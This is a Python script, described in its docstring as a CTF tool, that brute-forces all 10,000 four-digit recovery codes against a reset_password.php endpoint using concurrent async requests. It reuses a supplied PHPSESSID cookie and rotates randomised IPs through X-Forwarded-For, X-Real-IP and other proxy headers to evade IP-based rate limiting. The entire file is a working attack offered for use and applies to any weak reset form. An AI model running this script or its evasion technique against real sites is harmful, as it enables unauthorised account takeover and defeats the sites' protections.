#!/usr/bin/env python3
"""
CTF - reset_password.php recovery code brute-force (async version)
Tries every 4-digit code (0000-9999) against the reset_password.php endpoint.
Spoofs the client IP via several proxy headers to bypass IP-based rate limiting.
"""
import asyncio
import random
import sys

import aiohttp
from rich.console import Console
from rich.prompt import Prompt
from rich.progress import Progress

console = Console()

# --- If this text is NOT in the response, the code is treated as correct ---
FAIL_MARKER = "Invalid or expired recovery code!"

# --- Markers that indicate the server is rate limiting us ---
RATE_LIMIT_MARKERS = ("Too many", "rate limit", "Slow down", "try again later")

# Number of concurrent requests. Lower it if you keep getting rate limited.
CONCURRENCY = 20
# Delay (seconds) added before each request. 0 = as fast as possible.
PER_REQUEST_DELAY = 0.0
# How long to back off (seconds) when a rate-limit response is detected.
BACKOFF_SECONDS = 2.0
# Max retries per code when rate limited.
MAX_RETRIES = 5

TIMEOUT = aiohttp.ClientTimeout(total=8)


def build_headers(target, port):
    return {
        "User-Agent": "Mozilla/5.0 (X11; Ubuntu; Linux x86_64; rv:129.0) "
                      "Gecko/20100101 Firefox/129.0",
        "Accept": "text/html,application/xhtml+xml,application/xml;q=0.9,*/*;q=0.8",
        "Accept-Language": "en-US,en;q=0.5",
        "Content-Type": "application/x-www-form-urlencoded",
        "Origin": f"http://{target}:{port}",
        "Referer": f"http://{target}:{port}/reset_password.php",
        "Connection": "keep-alive",
    }


def random_ip():
    return ".".join(str(random.randint(1, 254)) for _ in range(4))


def spoof_headers():
    """Randomized IP in several common proxy headers to dodge IP-based limits."""
    ip = random_ip()
    return {
        "X-Forwarded-For": ip,
        "X-Real-IP": ip,
        "X-Client-IP": ip,
        "X-Originating-IP": ip,
        "Forwarded": f"for={ip}",
        "Client-IP": ip,
    }


def is_rate_limited(status, text):
    if status == 429:
        return True
    lowered = text.lower()
    return any(m.lower() in lowered for m in RATE_LIMIT_MARKERS)


async def try_code(session, url, headers, cookies, code, found, progress, task):
    """Try a single code. On success it sets `found` and returns the code."""
    if found.is_set():            # someone else already found it -> skip
        return None

    data = {"recovery_code": code, "s": "179"}

    for attempt in range(MAX_RETRIES):
        if found.is_set():
            return None
        if PER_REQUEST_DELAY:
            await asyncio.sleep(PER_REQUEST_DELAY)

        req_headers = {**headers, **spoof_headers()}
        try:
            async with session.post(url, headers=req_headers, data=data,
                                    cookies=cookies) as resp:
                status = resp.status
                text = await resp.text()
        except (aiohttp.ClientError, asyncio.TimeoutError) as e:
            console.print(f"[red]Request error ({code}): {e}[/]")
            await asyncio.sleep(BACKOFF_SECONDS)
            continue

        # Rate limited -> back off and retry the same code
        if is_rate_limited(status, text):
            await asyncio.sleep(BACKOFF_SECONDS * (attempt + 1))  # progressive backoff
            continue

        progress.update(task, advance=1)
        if FAIL_MARKER not in text:
            found.set()
            return code
        return None

    # Gave up after MAX_RETRIES
    progress.update(task, advance=1)
    return None


async def brute_force(target, port, cookie):
    url = f"http://{target}:{port}/reset_password.php"
    headers = build_headers(target, port)
    cookies = {"PHPSESSID": cookie}
    found = asyncio.Event()
    result = {"code": None}

    connector = aiohttp.TCPConnector(limit=CONCURRENCY, ssl=False)
    sem = asyncio.Semaphore(CONCURRENCY)

    async with aiohttp.ClientSession(connector=connector, timeout=TIMEOUT) as session:
        with Progress(console=console) as progress:
            task = progress.add_task("[cyan]Trying recovery codes...", total=10000)

            async def worker(code):
                async with sem:
                    if found.is_set():
                        return
                    hit = await try_code(session, url, headers, cookies,
                                         code, found, progress, task)
                    if hit is not None:
                        result["code"] = hit

            tasks = [asyncio.create_task(worker(f"{c:04d}")) for c in range(10000)]

            # Stop as soon as the code is found
            for fut in asyncio.as_completed(tasks):
                await fut
                if found.is_set():
                    break

            # Cancel whatever is left
            for t in tasks:
                if not t.done():
                    t.cancel()
            await asyncio.gather(*tasks, return_exceptions=True)

    return result["code"]


def main():
    console.print("[bold blue]Starting async brute-force...[/]")
    target = Prompt.ask("[bold green]Target IP[/]")
    port = Prompt.ask("[bold green]Port[/]", default="1337")
    cookie = Prompt.ask("[bold green]PHPSESSID cookie[/]")

    code = asyncio.run(brute_force(target, port, cookie))

    if code:
        console.print(f"\n[bold green]Correct recovery code: {code}[/]")
    else:
        console.print("\n[bold yellow]No code matched. "
                      "Check FAIL_MARKER or the 's' field.[/]")


if __name__ == "__main__":
    try:
        main()
    except KeyboardInterrupt:
        console.print("\n[red]Aborted.[/]")
        sys.exit(1)
